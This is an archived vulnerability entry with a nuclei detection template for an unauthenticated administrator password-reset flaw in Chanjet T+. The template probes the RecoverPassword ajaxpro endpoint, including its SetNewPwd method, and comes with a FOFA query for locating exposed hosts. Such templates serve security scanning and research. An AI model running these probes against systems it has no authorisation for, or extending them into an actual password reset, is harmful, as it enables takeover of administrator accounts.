---
title: 'chanjet-tplus-unauth-passreset: Chanjet Tplus - Unauthorized Password Reset'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: chanjet-tplus
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/chanjet-tplus/chanjet-tplus-unauth-passreset.yaml
biupoc_url: https://poc.biu.life/ti/sKdVdP0KS2gyFy8NZcqe9UawXhT5sRsUTUpbU3xV8VRiHDdOwBypoj5r65rKIry8b54WXFYhm717NVELBy0NRg0r2Y14tyKGRL58-bAjsHTIkuDvKq0
references:
- https://github.com/projectdiscovery/nuclei-templates/issues/9141
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%94%A8%E5%8F%8B-%E7%95%85%E6%8D%B7%E9%80%9AT+-RecoverPassword.aspx-%E7%AE%A1%E7%90%86%E5%91%98%E5%AF%86%E7%A0%81%E4%BF%AE%E6%94%B9%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17684749.html
- https://stack.chaitin.com/poc/detail/4557
- https://github.com/ax1sX/SecurityList/blob/main/Other_OA/Chanjet.md
- https://blog.csdn.net/jack8674/article/details/143743552
- https://peiqi.wgpsec.org/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9AT+%20GetStoreWarehouseByStore%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
---

# chanjet-tplus-unauth-passreset: Chanjet Tplus - Unauthorized Password Reset

> 数据来源：[BiuPoC](https://poc.biu.life/ti/sKdVdP0KS2gyFy8NZcqe9UawXhT5sRsUTUpbU3xV8VRiHDdOwBypoj5r65rKIry8b54WXFYhm717NVELBy0NRg0r2Y14tyKGRL58-bAjsHTIkuDvKq0) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：chanjet-tplus
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

There is an unauthorized administrator password modification vulnerability in UF Chanjet T+ RecoverPassword.aspx. An attacker can use this vulnerability to modify the administrator account password to log in to the backend.

## PoC

```yaml
id: chanjet-tplus-unauth-passreset

info:
  name: Chanjet Tplus - Unauthorized Password Reset
  author: 0xr2r
  severity: high
  description: |
    There is an unauthorized administrator password modification vulnerability in UF Chanjet T+ RecoverPassword.aspx. An attacker can use this vulnerability to modify the administrator account password to log in to the backend.
  reference:
    - https://cn-sec.com/archives/1377207.html
    - https://www.chanjet.com
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="畅捷通-TPlus"
  tags: tplus,unauth,chanjet,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/tplus/ajaxpro/RecoverPassword,App_Web_recoverpassword.aspx.cdcab7d2.ashx?method={{randbase(6)}}"
      - "{{BaseURL}}/tplus/ajaxpro/RecoverPassword,App_Web_recoverpassword.aspx.cdcab7d2.ashx?method=SetNewPwd"

    matchers:
      - type: dsl
        dsl:
          - "contains(body_1, 'tplus”应用程序中的服务器错误')"
          - "!contains(body_2, '>请重新登录')"
        condition: and
# digest: 4a0a00473045022100ee5d76f9d0359b4ee9c5c226f78be63f4e09df7a7cfc957a6743cd00db4bc9340220267ccfcd5b21a7ce012ed96ac32d642ef92312d36a30820a7869a9fa0e21982d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_chanjet-tplus-unauth-passreset-chanjet-tplus-unauthorized-password-reset.yaml`](../../pocs/2025/2025_chanjet-tplus-unauth-passreset-chanjet-tplus-unauthorized-password-reset.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/chanjet-tplus/chanjet-tplus-unauth-passreset.yaml
- https://github.com/projectdiscovery/nuclei-templates/issues/9141
- https://github.com/Threekiii/Vulnerability-Wiki/blob/master/docs-base/docs/webapp/%E7%94%A8%E5%8F%8B-%E7%95%85%E6%8D%B7%E9%80%9AT+-RecoverPassword.aspx-%E7%AE%A1%E7%90%86%E5%91%98%E5%AF%86%E7%A0%81%E4%BF%AE%E6%94%B9%E6%BC%8F%E6%B4%9E.md
- https://www.cnblogs.com/pursue-security/p/17684749.html
- https://stack.chaitin.com/poc/detail/4557
- https://github.com/ax1sX/SecurityList/blob/main/Other_OA/Chanjet.md
- https://blog.csdn.net/jack8674/article/details/143743552
- https://peiqi.wgpsec.org/wiki/webapp/%E7%94%A8%E5%8F%8B/%E7%94%A8%E5%8F%8B%20%E7%95%85%E6%8D%B7%E9%80%9AT+%20GetStoreWarehouseByStore%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.html
